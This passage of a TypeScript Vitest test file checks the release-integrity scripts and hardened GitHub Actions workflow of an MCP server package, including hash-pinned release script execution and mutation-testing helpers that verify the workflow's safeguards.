import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmodSync,
  existsSync,
  linkSync,
  lstatSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  realpathSync,
  symlinkSync,
  writeFileSync
} from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { load } from "js-yaml";
import ts from "typescript";
import { describe, expect, it } from "vitest";
import {
  assertChannelVersionAdvance,
  assertMcpbAssetVersion,
  assertReleaseTagMatchesVersion,
  auditReleaseBodyFile,
  candidateRunIds,
  createReleaseBodyFile,
  evaluateConvergentCount,
  evaluateMcpbCandidateRun,
  evaluateMcpbReleaseState,
  evaluateReleaseChecks,
  extractReleaseBody,
  flattenPaginatedArrays,
  flattenPaginatedField,
  REQUIRED_RELEASE_CHECKS
} from "../scripts/check-release-integrity.mjs";
// @ts-expect-error — .mjs safety helpers have no declaration file; the release invariant exercises their pure contract.
import {
  nativeBinaryReason,
  portableArchiveKey,
  portableArchivePath,
  resolveRequiredDependencyRefs
} from "../scripts/lib/mcpb-safety.mjs";
// @ts-expect-error — .mjs consumer helpers have no declaration file; the release invariant exercises cleanup behavior.
import { createOwnedScratch, removeOwnedScratch } from "../scripts/mcpb-consumer.mjs";
// @ts-expect-error — .mjs workflow helper has no declaration file; tests exercise its injected process core.
import {
  NPM_CI_RETRY_POLICY,
  npmCiProcessSpec,
  runNpmCiAttempt,
  runNpmCiWithRetry
} from "../scripts/npm-ci-with-retry.mjs";
import {
  NPM_CI_ALWAYS_CONDITION,
  NPM_CI_AUDIT_COMMAND,
  NPM_CI_BASH_DEFAULT_JOBS,
  NPM_CI_COMMAND_DIGESTS,
  NPM_CI_ENTRYPOINT_SOURCE_SHA256,
  NPM_CI_HELPER_COMMAND,
  NPM_CI_HELPER_POLICY_PROBLEM,
  NPM_CI_HELPER_SOURCE_SHA256,
  NPM_CI_INSTALL_STEP_NAME,
  NPM_CI_JOB_ENVIRONMENTS,
  NPM_CI_JOB_RUNNERS,
  NPM_CI_MAIN_REF_CONDITION,
  NPM_CI_PREAUDIT_DIGESTS,
  NPM_CI_PREINSTALL_DIGESTS,
  NPM_CI_SETUP_INPUTS,
  NPM_CI_WORKFLOW_JOB_TIMEOUTS,
  NPM_CI_WORKFLOW_PROBLEM
} from "./npm-ci-workflow-contract-fixtures.ts";
import { ReleaseMutationPlan } from "./release-mutation-plan.js";
import {
  SPLIT_CONTRACT_SHA256,
  SPLIT_FORBIDDEN_PUBLICATION_MARKERS,
  SPLIT_FULL_ARCHIVE_MANIFEST_BINDING,
  SPLIT_GITHUB_RELEASE_NEEDS,
  SPLIT_HANDOFF_FILES,
  SPLIT_RELEASE_ASSET_ASSIGNMENT_BODY,
  SPLIT_RELEASE_ASSET_INVENTORY,
  SPLIT_RELEASE_DIRECTIVE_PATH,
  SPLIT_REVIEWED_IDENTITY_BODIES,
  SPLIT_STEP_OWNERS,
  SPLIT_VERIFY_OUTPUTS,
  SPLIT_VERIFY_STEP_NAMES
} from "./release-split-contract-fixtures.ts";

const SPLIT_FIXTURE_SHA256 = "2f9e37530b055c620847914911f8bc1c5a139cf3c5dbdfe43020f3d58c5301f7";
const SPLIT_PROJECTION_SHA256 = "a559a3b44f98deba5ff9a0299a2c3296b9b965369761bf63cdd90db1ae16ccf9";
const NPM_CI_CONTRACT_FIXTURE_SHA256 = "69e5f13bde5a016cde09e8037b6c6d3e225cca8c217912f0e6a07db8e44eaad7";

interface WorkflowJob {
  id: number;
  name: string;
  status: "completed" | "in_progress";
  conclusion: string | null;
  started_at: string;
  run_id: number;
  run_attempt: number;
  head_sha: string;
  workflow_name: string;
}

function runReleaseIntegrityCli(args: string[], input = "", extraEnv: Record<string, string> = {}) {
  return spawnSync(
    process.execPath,
    [fileURLToPath(new URL("../scripts/check-release-integrity.mjs", import.meta.url)), ...args],
    {
      encoding: "utf8",
      env: { ...process.env, ...extraEnv },
      input
    }
  );
}

const TRUSTED_SOURCE_SHA = "252c54c0e0d4939c9f7b93470a4a2d7c7a0ac78c";
const RELEASE_JOB_CLOCK_GUARD = `  local now remaining
  if ! now=$(/bin/date +%s) || ! [[ "$now" =~ ^[1-9][0-9]*$ ]]; then
    echo "::error::Current epoch is unavailable or malformed" >&2
    return 2
  fi
  remaining=$((RELEASE_JOB_DEADLINE_EPOCH - now))`;
const MUTATED_RELEASE_JOB_CLOCK_GUARD = `  local now remaining
  if ! now=$(/bin/date +%s) || ! [[ "$now" =~ ^[1-9][0-9]*$ ]]; then
    echo "::error::Current epoch is unavailable or malformed" >&2
    return 2
  fi
  remaining=$((RELEASE_JOB_DEADLINE_EPOCH - RELEASE_JOB_DEADLINE_EPOCH))`;
const GH_READ_DEADLINE_GUARD = `${RELEASE_JOB_CLOCK_GUARD}\n  if [ "$remaining" -le 10 ]; then`;
const NPM_RESERVE_DEADLINE_GUARD = `${RELEASE_JOB_CLOCK_GUARD}\n  if [ "$remaining" -lt "$required" ]; then`;
const rawClockGuard = (guard: string) => `          ${guard.split("\n").join("\n          ")}`;
const RAW_GH_READ_DEADLINE_GUARD = `${rawClockGuard(RELEASE_JOB_CLOCK_GUARD)}
            if [ "$remaining" -le 10 ]; then`;
const MUTATED_RAW_GH_READ_DEADLINE_GUARD = `${rawClockGuard(MUTATED_RELEASE_JOB_CLOCK_GUARD)}
            if [ "$remaining" -le 10 ]; then`;
const GH_READ_GUARD_COUNT = 4;
const GH_READ_HELPER_COUNT = 5;
const GH_READ_API_CALL_COUNT = 43;
const RELEASE_DEADLINE_ENV_BINDING_COUNT = 2;
const RELEASE_FIXTURE_PROXY_UNSET_COUNT = 6;
const RELEASE_HARDENED_SHELL_COUNT = 9;
const RELEASE_SECRET_GITHUB_TOKEN_COUNT = 6;
const RELEASE_SINGLETON_DECODER_COUNT = 2;
const MCP_REGISTRY_STEP_NAME = "Publish exact stable manifest to MCP Registry with OIDC";
const TRUSTED_CI_RUN = Object.freeze({
  id: 30_726_087_813,
  name: "CI",
  path: ".github/workflows/ci.yml",
  event: "push",
  head_branch: "main",
  head_sha: TRUSTED_SOURCE_SHA,
  run_attempt: 1,
  status: "completed"
});

function job(
  name: string,
  id: number,
  conclusion: string | null = "success",
  status: WorkflowJob["status"] = "completed",
  runAttempt = TRUSTED_CI_RUN.run_attempt
): WorkflowJob {
  return {
    id,
    name,
    status,
    conclusion,
    started_at: new Date(Date.UTC(2026, 6, 25, 0, 0, id)).toISOString(),
    run_id: TRUSTED_CI_RUN.id,
    run_attempt: runAttempt,
    head_sha: TRUSTED_SOURCE_SHA,
    workflow_name: "CI"
  };
}

function allSuccessful(): WorkflowJob[] {
  return REQUIRED_RELEASE_CHECKS.map((name: string, index: number) => job(name, index + 1));
}

function evaluateChecks(jobs: WorkflowJob[], workflowRun = TRUSTED_CI_RUN) {
  return evaluateReleaseChecks(jobs, workflowRun, TRUSTED_SOURCE_SHA);
}

function releaseAsset(name: string, id: number) {
  return {
    id,
    name,
    state: "uploaded",
    content_type: "application/octet-stream",
    size: id,
    digest: `sha256:${id.toString(16).padStart(64, "0")}`
  };
}

const MCP_REGISTRY_NAME = "io.github.oomkapwn/enquire-mcp";
const MCP_REGISTRY_PACKAGE = "@oomkapwn/enquire-mcp";

type YamlRecord = Record<string, unknown>;

function yamlRecord(value: unknown): YamlRecord | null {
  return typeof value === "object" && value !== null && !Array.isArray(value) ? (value as YamlRecord) : null;
}

function yamlSteps(job: YamlRecord): YamlRecord[] {
  const value = job.steps;
  if (!Array.isArray(value)) return [];
  return value.map(yamlRecord).filter((step): step is YamlRecord => step !== null);
}

function namedStep(steps: YamlRecord[], name: string): YamlRecord | undefined {
  return steps.find((step) => step.name === name);
}

function runBody(step: YamlRecord | undefined): string {
  return typeof step?.run === "string" ? step.run : "";
}

const RELEASE_TRANSACTION_FIXTURE_KEY = "x-enquire-release-transaction-script-under-test";
const GITHUB_RUN_CHARACTER_LIMIT = 21_000;
const LOWERCASE_PROXY_UNSET = "builtin unset -v https_proxy http_proxy all_proxy";
const NPM_LOWERCASE_PIN_BLOCK =
  'npm_config_registry="$NPM_CONFIG_REGISTRY"\n' +
  'npm_config_proxy="$NPM_CONFIG_PROXY"\n' +
  'npm_config_https_proxy="$NPM_CONFIG_HTTPS_PROXY"\n' +
  'npm_config_cafile="$NPM_CONFIG_CAFILE"\n' +
  'npm_config_ca="$NPM_CONFIG_CA"\n' +
  'npm_config_strict_ssl="$NPM_CONFIG_STRICT_SSL"\n' +
  'npm_config_globalconfig="$NPM_CONFIG_GLOBALCONFIG"\n' +
  'npm_config_fetch_timeout="$NPM_CONFIG_FETCH_TIMEOUT"\n' +
  'npm_config_fetch_retries="$NPM_CONFIG_FETCH_RETRIES"\n' +
  "export npm_config_registry npm_config_proxy npm_config_https_proxy npm_config_cafile npm_config_ca\n" +
  "export npm_config_strict_ssl npm_config_globalconfig npm_config_fetch_timeout npm_config_fetch_retries";

function releaseTransactionWrapper(scriptHash: string): string {
  if (!/^[0-9a-f]{64}$/u.test(scriptHash)) throw new Error("release transaction hash must be lowercase SHA-256");
  return [
    "set -euo pipefail",
    LOWERCASE_PROXY_UNSET,
    'RELEASE_TRANSACTION_PATH=".github/scripts/release-mcpb-github-transaction.sh"',
    `if ! [[ "\${MCPB_RELEASE_WORKFLOW_SHA:-}" =~ ^[0-9a-f]{40}$ ]]; then`,
    '  echo "::error::Workflow commit SHA is missing or malformed"',
    "  exit 1",
    "fi",
    "if ! RELEASE_TRANSACTION_SNAPSHOT=$(",
    "  /usr/bin/env -i \\",
    "    GIT_CONFIG_NOSYSTEM=1 \\",
    "    GIT_CONFIG_SYSTEM=/dev/null \\",
    "    GIT_CONFIG_GLOBAL=/dev/null \\",
    "    GIT_CONFIG_COUNT=0 \\",
    "    GIT_NO_LAZY_FETCH=1 \\",
    "    GIT_NO_REPLACE_OBJECTS=1 \\",
    "    GIT_OPTIONAL_LOCKS=0 \\",
    "    GIT_TERMINAL_PROMPT=0 \\",
    "    /usr/bin/git --no-pager --no-replace-objects \\",
    '    --git-dir="$GITHUB_WORKSPACE/.git" \\',
    '    cat-file blob "$MCPB_RELEASE_WORKFLOW_SHA:$RELEASE_TRANSACTION_PATH"',
    "); then",
    '  echo "::error::GitHub Release transaction script could not be read from the workflow commit"',
    "  exit 1",
    "fi",
    `RELEASE_TRANSACTION_SHA256="${scriptHash}"`,
    "if ! RELEASE_TRANSACTION_ACTUAL_SHA256=$(",
    "  builtin printf '%s' \"$RELEASE_TRANSACTION_SNAPSHOT\" | /usr/bin/sha256sum",
    "); then",
    '  echo "::error::GitHub Release transaction snapshot could not be hashed"',
    "  exit 1",
    "fi",
    `RELEASE_TRANSACTION_ACTUAL_SHA256=\${RELEASE_TRANSACTION_ACTUAL_SHA256%% *}`,
    'if ! [[ "$RELEASE_TRANSACTION_ACTUAL_SHA256" =~ ^[0-9a-f]{64}$ ]] ||',
    '   [ "$RELEASE_TRANSACTION_ACTUAL_SHA256" != "$RELEASE_TRANSACTION_SHA256" ]; then',
    '  echo "::error::GitHub Release transaction script differs from the reviewed workflow identity"',
    "  exit 1",
    "fi",
    "builtin printf '%s\\n' \"$RELEASE_TRANSACTION_SNAPSHOT\" |",
    "  /bin/bash --noprofile --norc -p -e -o pipefail -s --",
    ""
  ].join("\n");
}

function normalizedReleaseTransactionFixture(script: string): string {
  const repositoryCount = mutationMatchCount(script, "$MCPB_RELEASE_REPOSITORY");
  const channelCount = mutationMatchCount(script, "$MCPB_RELEASE_CHANNEL");
  if (
    repositoryCount < 1 ||
    channelCount < 1 ||
    script.includes("${{") ||
    !script.endsWith("\n") ||
    script.endsWith("\n\n")
  ) {
    return "";
  }
  return script
    .slice(0, -1)
    .split("$MCPB_RELEASE_REPOSITORY")
    .join(`\${{ github.repository }}`)
    .split("$MCPB_RELEASE_CHANNEL")
    .join(`\${{ steps.dist_tag.outputs.tag }}`);
}

function releaseWorkflowFixture(workflow: string, script: string): string {
  const normalized = normalizedReleaseTransactionFixture(script);
  if (normalized.length === 0) {
    throw new Error("release transaction fixture requires one terminal LF and pinned repository/channel variables");
  }
  const fixture = normalized
    .split("\n")
    .map((line) => `          ${line}`)
    .join("\n");
  return `${workflow.trimEnd()}\n${RELEASE_TRANSACTION_FIXTURE_KEY}: |\n${fixture}\n`;
}

function releaseTransactionFixtureBody(document: YamlRecord | null): string {
  const value = document?.[RELEASE_TRANSACTION_FIXTURE_KEY];
  return typeof value === "string" && value.endsWith("\n") && !value.endsWith("\n\n") ? value.slice(0, -1) : "";
}

function releaseTransactionRuntimeSnapshot(fixture: string): string {
  return fixture
    .split(`\${{ github.repository }}`)
    .join("$MCPB_RELEASE_REPOSITORY")
    .split(`\${{ steps.dist_tag.outputs.tag }}`)
    .join("$MCPB_RELEASE_CHANNEL");
}

function githubWorkflowSchemaProblems(source: string): string[] {
  let document: YamlRecord | null;
  try {
    document = yamlRecord(load(source));
  } catch {
    return ["GitHub workflow must be valid YAML"];
  }
  if (document === null) return ["GitHub workflow must be one mapping"];
  const problems: string[] = [];
  const walkEnvMaps = (value: unknown, path: string): void => {
    if (Array.isArray(value)) {
      value.forEach((entry, index) => {
        walkEnvMaps(entry, `${path}[${index}]`);
      });
      return;
    }
    const record = yamlRecord(value);
    if (record === null) return;
    for (const [key, entry] of Object.entries(record)) {
      if (key === "env") {
        const env = yamlRecord(entry);
        if (env !== null) {
          const seen = new Map<string, string>();
          for (const envKey of Object.keys(env)) {
            const folded = envKey.toLowerCase();
            const previous = seen.get(folded);
            if (previous !== undefined && previous !== envKey) {
              problems.push(`GitHub env map ${path}.env has case-insensitive duplicate ${previous}/${envKey}`);
            }
            seen.set(folded, envKey);
          }
        }
      }
      walkEnvMaps(entry, `${path}.${key}`);
    }
  };
  walkEnvMaps(document, "workflow");
  const jobs = yamlRecord(document.jobs) ?? {};
  for (const [jobName, jobValue] of Object.entries(jobs)) {
    for (const [stepIndex, step] of yamlSteps(yamlRecord(jobValue) ?? {}).entries()) {
      const body = runBody(step);
      if (body.length > GITHUB_RUN_CHARACTER_LIMIT) {
        problems.push(
          `GitHub run command jobs.${jobName}.steps[${stepIndex}] has ${body.length} characters; maximum is ${GITHUB_RUN_CHARACTER_LIMIT}`
        );
      }
    }
  }
  return problems;
}

const RELEASE_TRIGGER_PROBLEM = "release workflow must be tag-push-only for the exact v* namespace";

function releaseTriggerProblems(workflow: string): string[] {
  let document: YamlRecord | null = null;
  try {
    document = yamlRecord(load(workflow));
  } catch {
    return ["release.yml must be valid YAML"];
  }
  const trigger = yamlRecord(document?.on);
  const push = yamlRecord(trigger?.push);
  const tags = push?.tags;
  if (
    trigger === null ||
    JSON.stringify(Object.keys(trigger).sort()) !== JSON.stringify(["push"]) ||
    push === null ||
    JSON.stringify(Object.keys(push).sort()) !== JSON.stringify(["tags"]) ||
    !Array.isArray(tags) ||
    tags.length !== 1 ||
    tags[0] !== "v*"
  ) {
    return [RELEASE_TRIGGER_PROBLEM];
  }
  return [];
}

type MutationReplacer = (match: string, offset: number, source: string) => string;

/** Count non-overlapping mutation targets using the same semantics as string replacement. */
function mutationMatchCount(source: string, needle: string): number {
  if (needle.length === 0) throw new Error("mutation needle must not be empty");
  let count = 0;
  let offset = 0;
  while (true) {
    const match = source.indexOf(needle, offset);
    if (match === -1) return count;
    count++;
    offset = match + needle.length;
  }
}

/** Require an exact live source shape before applying a structural-test mutation. */
function assertMutationPreconditions(source: string, needle: string, expectedOccurrences: number): void {
  if (!Number.isSafeInteger(expectedOccurrences) || expectedOccurrences < 1) {
    throw new Error("mutation expectedOccurrences must be a positive safe integer");
  }
  const actualOccurrences = mutationMatchCount(source, needle);
  if (actualOccurrences !== expectedOccurrences) {
    throw new Error(
      `mutation needle ${String(needle)} expected ${expectedOccurrences} occurrence(s), found ${actualOccurrences}`
    );
  }
}

/** Expand the four substitution tokens supported when String.replace receives a string search value. */
function expandLiteralReplacement(source: string, needle: string, replacement: string, offset: number): string {
  let expanded = "";
  for (let index = 0; index < replacement.length; index++) {
    const current = replacement.charAt(index);
    if (current !== "$") {
      expanded += current;
      continue;
    }
    const next = replacement.charAt(index + 1);
    if (next === "$") expanded += "$";
    else if (next === "&") expanded += needle;
    else if (next === "`") expanded += source.slice(0, offset);
    else if (next === "'") expanded += source.slice(offset + needle.length);
    else {
      expanded += "$";
      continue;
    }
    index++;
  }
  return expanded;
}

/** Replace the first literal target after an exact census. */
function replaceExactly(
  source: string,
  needle: string,
  replacement: string | MutationReplacer,
  expectedOccurrences = 1
): string {
  assertMutationPreconditions(source, needle, expectedOccurrences);
  const offset = source.indexOf(needle);
  const literalReplacement =
    typeof replacement === "string"
      ? expandLiteralReplacement(source, needle, replacement, offset)
      : String(replacement(needle, offset, source));
  const mutated = source.slice(0, offset) + literalReplacement + source.slice(offset + needle.length);
  if (mutated === source) throw new Error(`mutation needle ${String(needle)} did not change its source`);
  return mutated;
}

/** Replace every target only after proving its exact current source count. */
function replaceAllExactly(
  source: string,
  needle: string,
  replacement: string | MutationReplacer,
  expectedOccurrences = 1
): string {
  assertMutationPreconditions(source, needle, expectedOccurrences);
  const fragments: string[] = [];
  let cursor = 0;
  while (true) {
    const offset = source.indexOf(needle, cursor);
    if (offset === -1) break;
    fragments.push(source.slice(cursor, offset));
    fragments.push(
      typeof replacement === "string"
        ? expandLiteralReplacement(source, needle, replacement, offset)
        : String(replacement(needle, offset, source))
    );
    cursor = offset + needle.length;
  }
  fragments.push(source.slice(cursor));
  const mutated = fragments.join("");
  if (mutated === source) throw new Error(`mutation needle ${String(needle)} did not change its source`);
  return mutated;
}

const RELEASE_MUTATION_MATRIX_TEST_TITLE =
  "keeps release.yml wired to the shared evaluator and an exact mirrored inventory";
const RELEASE_MUTATION_MATRIX_SUITE_TITLE = "release identity and exact required-job gate";
const RELEASE_MUTATION_MATRIX_START = [
  "    const releaseWorkflow = readFileSync(",
  'new URL("../.github/workflows/release.yml", import.meta.url), "utf8");'
].join("");
const RELEASE_MUTATION_SELF_CONTROL_COUNT = 20;
const RELEASE_MUTATION_PROJECT_FIRST_COUNT = 310;
const RELEASE_MUTATION_PROJECT_ALL_COUNT = 20;
const RELEASE_MUTATION_PROJECT_TOTAL_COUNT = RELEASE_MUTATION_PROJECT_FIRST_COUNT + RELEASE_MUTATION_PROJECT_ALL_COUNT;
const RELEASE_MUTATION_REGISTRY_ADAPTER_PROPERTY = "registryEvaluatorProblems";
const RELEASE_MUTATION_REGISTRY_STEP_ADAPTER_PROPERTY = "registryStepProblems";
const RELEASE_MUTATION_NPM_ADAPTER_PROPERTY = "npmContractProblems";
const RELEASE_MUTATION_NPM_EVALUATOR_ADAPTER_PROPERTY = "npmEvaluatorProblems";
const RELEASE_MUTATION_NPM_WORKFLOW_ADAPTER_PROPERTY = "npmWorkflowProblems";
const RELEASE_MUTATION_REGISTRY_PROBLEM =
  "MCP Registry reconciliation must retain exact identity, lifecycle, absence, and convergence semantics";
const RELEASE_MUTATION_REGISTRY_WORKFLOW_PROBLEM =
  "stable MCP Registry publication must bind exact source manifests, one pinned publisher write, and bounded readback";
const RELEASE_MUTATION_NPM_PROBLEM =
  "npm provenance must bind the tag-push context before the sole publish and verify two exact attestations without credentials";
const RELEASE_MUTATION_DECLARATIVE_METHODS: ReadonlySet<string> = new Set([
  "execute",
  "executeRemaining",
  "executeThrough",
  "registerCase",
  "registerMutation",
  "registerSource",
  "seal"
]);
const RELEASE_MUTATION_DECLARATIVE_STATUS_PROPERTIES: ReadonlySet<string> = new Set([
  "caseExecutions",
  "expectationExecutions",
  "phase"
]);
const RELEASE_MUTATION_EXPECT_STATIC_METHODS: ReadonlySet<string> = new Set(["arrayContaining", "stringMatching"]);

const RELEASE_TRANSACTION_EXPECTED_PROBLEM_RUNS: ReadonlyArray<readonly [problem: string, count: number]> = [
  ["token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection", 1],
  ["GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot", 5],
  ["token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection", 4],
  ["GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot", 2],
  ["GitHub latest-release absence must be one strict HTTP identity, never stderr text", 6],
  ["every release snapshot must bind the exact canonical title and CHANGELOG body", 1],
  ["token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection", 1],
  ["draft creation must be one bounded write followed by exact readback without replay", 6],
  ["token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection", 1],
  ["draft creation must be one bounded write followed by exact readback without replay", 2],
  ["every release snapshot must bind the exact canonical title and CHANGELOG body", 1],
  ["each missing release asset must use one retry-free POST and exact no-replay reconciliation", 16],
  ["the exact six-asset identity and bytes must remain frozen across publication", 1],
  ["release publication must be one bounded PATCH followed by exact-ID convergence without replay", 15],
  ["GitHub Release recovery must expose no delete, clobber, or transport-replay path", 7]
];

/**
 * Pin the exact detector identity selected for every legacy GitHub Release transaction mutation.
 *
 * @param source - Complete release-integrity test source.
 * @returns Stable diagnostics; empty only for 69 direct literal records, one exact assertion loop, and
 * its canonical detector binding.
 */
function releaseTransactionExpectationIdentityProblems(source: string): string[] {
  const sourceFile = ts.createSourceFile(
    "release-integrity.test.ts",
    source,
    ts.ScriptTarget.Latest,
    true,
    ts.ScriptKind.TS
  );
  const problems: string[] = [];
  const expectedProblemProfile: string[] = [];
  for (let runIndex = 0; runIndex < RELEASE_TRANSACTION_EXPECTED_PROBLEM_RUNS.length; runIndex++) {
    const [problem, count] = RELEASE_TRANSACTION_EXPECTED_PROBLEM_RUNS[runIndex]!;
    for (let countIndex = 0; countIndex < count; countIndex++) {
      expectedProblemProfile[expectedProblemProfile.length] = problem;
    }
  }
  const caseDeclarations: ts.VariableDeclaration[] = [];
  const assertionLoops: ts.ForStatement[] = [];
  const matrixCallbacks: ts.Block[] = [];
  let caseIdentifierReferences = 0;
  let genericNonemptyAssertions = 0;
  let topLevelDetectorDeclarations = 0;
  let otherDetectorBindings = 0;
  let detectorWrites = 0;

  const directIdentifier = (node: ts.Expression | undefined, name: string): boolean =>
    node !== undefined && ts.isIdentifier(node) && node.text === name;
  const bindingContainsDetector = (name: ts.BindingName | ts.Identifier): boolean => {
    if (ts.isIdentifier(name)) return name.text === "githubReleaseTransactionProblems";
    return name.elements.some((element) => ts.isBindingElement(element) && bindingContainsDetector(element.name));
  };
  const assignmentTargetContainsDetector = (node: ts.Expression): boolean => {
    if (ts.isIdentifier(node)) return node.text === "githubReleaseTransactionProblems";
    if (
      ts.isParenthesizedExpression(node) ||
      ts.isAsExpression(node) ||
      ts.isTypeAssertionExpression(node) ||
      ts.isNonNullExpression(node)
    ) {
      return assignmentTargetContainsDetector(node.expression);
    }
    if (ts.isArrayLiteralExpression(node)) {
      return node.elements.some(
        (element) => !ts.isOmittedExpression(element) && assignmentTargetContainsDetector(element)
      );
    }
    if (ts.isObjectLiteralExpression(node)) {
      return node.properties.some((property) => {
        if (ts.isShorthandPropertyAssignment(property)) {
          return property.name.text === "githubReleaseTransactionProblems";
        }
        if (ts.isPropertyAssignment(property)) {
          return assignmentTargetContainsDetector(property.initializer);
        }
        return ts.isSpreadAssignment(property) && assignmentTargetContainsDetector(property.expression);
      });
    }
    if (ts.isSpreadElement(node)) return assignmentTargetContainsDetector(node.expression);
    if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
      return assignmentTargetContainsDetector(node.left);
    }
    return false;
  };
  const assignmentOperatorKinds: ReadonlySet<ts.SyntaxKind> = new Set([
    ts.SyntaxKind.EqualsToken,
    ts.SyntaxKind.PlusEqualsToken,
    ts.SyntaxKind.MinusEqualsToken,
    ts.SyntaxKind.AsteriskEqualsToken,
    ts.SyntaxKind.AsteriskAsteriskEqualsToken,
    ts.SyntaxKind.SlashEqualsToken,
    ts.SyntaxKind.PercentEqualsToken,
    ts.SyntaxKind.LessThanLessThanEqualsToken,
    ts.SyntaxKind.GreaterThanGreaterThanEqualsToken,
    ts.SyntaxKind.GreaterThanGreaterThanGreaterThanEqualsToken,
    ts.SyntaxKind.AmpersandEqualsToken,
    ts.SyntaxKind.BarEqualsToken,
    ts.SyntaxKind.CaretEqualsToken,
    ts.SyntaxKind.BarBarEqualsToken,
    ts.SyntaxKind.AmpersandAmpersandEqualsToken,
    ts.SyntaxKind.QuestionQuestionEqualsToken
  ]);
  const directDetectorCall = (node: ts.Expression | undefined): node is ts.CallExpression =>
    node !== undefined &&
    ts.isCallExpression(node) &&
    node.questionDotToken === undefined &&
    node.typeArguments === undefined &&
    directIdentifier(node.expression, "githubReleaseTransactionProblems") &&
    node.arguments.length === 1;
  const directExpectOfDetector = (node: ts.Expression | undefined): node is ts.CallExpression =>
    node !== undefined &&
    ts.isCallExpression(node) &&
    node.questionDotToken === undefined &&
    node.typeArguments === undefined &&
    directIdentifier(node.expression, "expect") &&
    directDetectorCall(node.arguments[0]);

  const visit = (node: ts.Node): void => {
    const callTitle = ts.isCallExpression(node) ? node.arguments[0] : undefined;
    const callCallback = ts.isCallExpression(node) ? node.arguments[1] : undefined;
    if (
      ts.isCallExpression(node) &&
      directIdentifier(node.expression, "it") &&
      callTitle !== undefined &&
      ts.isStringLiteral(callTitle) &&
      callTitle.text === RELEASE_MUTATION_MATRIX_TEST_TITLE &&
      callCallback !== undefined &&
      ts.isArrowFunction(callCallback) &&
      ts.isBlock(callCallback.body)
    ) {
      matrixCallbacks.push(callCallback.body);
    }
    if (ts.isFunctionDeclaration(node) && node.name?.text === "githubReleaseTransactionProblems") {
      if (node.parent === sourceFile) topLevelDetectorDeclarations++;
      else otherDetectorBindings++;
    } else if ((ts.isVariableDeclaration(node) || ts.isParameter(node)) && bindingContainsDetector(node.name)) {
      otherDetectorBindings++;
    } else if (
      (ts.isFunctionExpression(node) ||
        ts.isClassDeclaration(node) ||
        ts.isClassExpression(node) ||
        ts.isEnumDeclaration(node) ||
        ts.isModuleDeclaration(node) ||
        ts.isImportEqualsDeclaration(node)) &&
      node.name !== undefined &&
      ts.isIdentifier(node.name) &&
      node.name.text === "githubReleaseTransactionProblems"
    ) {
      otherDetectorBindings++;
    } else if (ts.isImportDeclaration(node)) {
      const importClause = node.importClause;
      if (
        importClause?.name?.text === "githubReleaseTransactionProblems" ||
        (importClause?.namedBindings !== undefined &&
          (ts.isNamespaceImport(importClause.namedBindings)
            ? importClause.namedBindings.name.text === "githubReleaseTransactionProblems"
            : importClause.namedBindings.elements.some(
                (element) => element.name.text === "githubReleaseTransactionProblems"
              )))
      ) {
        otherDetectorBindings++;
      }
    }
    if (
      ts.isBinaryExpression(node) &&
      assignmentOperatorKinds.has(node.operatorToken.kind) &&
      assignmentTargetContainsDetector(node.left)
    ) {
      detectorWrites++;
    }
    if (
      (ts.isPrefixUnaryExpression(node) || ts.isPostfixUnaryExpression(node)) &&
      (node.operator === ts.SyntaxKind.PlusPlusToken || node.operator === ts.SyntaxKind.MinusMinusToken) &&
      assignmentTargetContainsDetector(node.operand)
    ) {
      detectorWrites++;
    }
    if (
      (ts.isForOfStatement(node) || ts.isForInStatement(node)) &&
      !ts.isVariableDeclarationList(node.initializer) &&
      assignmentTargetContainsDetector(node.initializer)
    ) {
      detectorWrites++;
    }
    if (
      ts.isVariableDeclaration(node) &&
      ts.isIdentifier(node.name) &&
      node.name.text === "releaseTransactionMutationCases"
    ) {
      caseDeclarations.push(node);
    }
    if (ts.isIdentifier(node) && node.text === "releaseTransactionMutationCases") caseIdentifierReferences++;
    if (ts.isForStatement(node)) {
      const loopDeclaration =
        node.initializer !== undefined &&
        ts.isVariableDeclarationList(node.initializer) &&
        node.initializer.declarations.length === 1
          ? node.initializer.declarations[0]
          : undefined;
      if (
        loopDeclaration !== undefined &&
        ts.isIdentifier(loopDeclaration.name) &&
        loopDeclaration.name.text === "mutationIndex"
      ) {
        assertionLoops.push(node);
      }
    }
    if (
      ts.isCallExpression(node) &&
      node.arguments.length === 1 &&
      ts.isArrayLiteralExpression(node.arguments[0]!) &&
      node.arguments[0]!.elements.length === 0 &&
      ts.isPropertyAccessExpression(node.expression) &&
      node.expression.name.text === "toEqual" &&
      ts.isPropertyAccessExpression(node.expression.expression) &&
      node.expression.expression.name.text === "not" &&
      directExpectOfDetector(node.expression.expression.expression)
    ) {
      genericNonemptyAssertions++;
    }
    ts.forEachChild(node, visit);
  };
  visit(sourceFile);

  if (topLevelDetectorDeclarations !== 1 || otherDetectorBindings !== 0) {
    problems.push(
      `release transaction detector must have one top-level function declaration and no other runtime bindings, found top-level ${topLevelDetectorDeclarations}, other ${otherDetectorBindings}`
    );
  }
  if (detectorWrites !== 0) {
    problems.push(`release transaction detector binding must never be reassigned, found ${detectorWrites} write(s)`);
  }
  if (expectedProblemProfile.length !== 69) {
    problems.push(
      `release transaction exact expectation profile must contain 69 identities, found ${expectedProblemProfile.length}`
    );
  }
  if (caseIdentifierReferences !== 2) {
    problems.push(
      `release transaction mutation cases must have one declaration and one exact loop reference, found ${caseIdentifierReferences}`
    );
  }
  if (genericNonemptyAssertions !== 0) {
    problems.push(
      `release transaction detector assertions must select an exact problem identity, found ${genericNonemptyAssertions} generic nonempty assertion(s)`
    );
  }
  if (caseDeclarations.length !== 1) {
    problems.push(
      `release transaction mutation cases expected one direct declaration, found ${caseDeclarations.length}`
    );
  } else {
    const declaration = caseDeclarations[0]!;
    const declarationList = declaration.parent;
    const declarationStatement = ts.isVariableDeclarationList(declarationList) ? declarationList.parent : undefined;
    const initializer = declaration.initializer;
    if (
      !ts.isVariableDeclarationList(declarationList) ||
      (declarationList.flags & ts.NodeFlags.Const) === 0 ||
      declarationList.declarations.length !== 1 ||
      declarationStatement === undefined ||
      !ts.isVariableStatement(declarationStatement) ||
      initializer === undefined ||
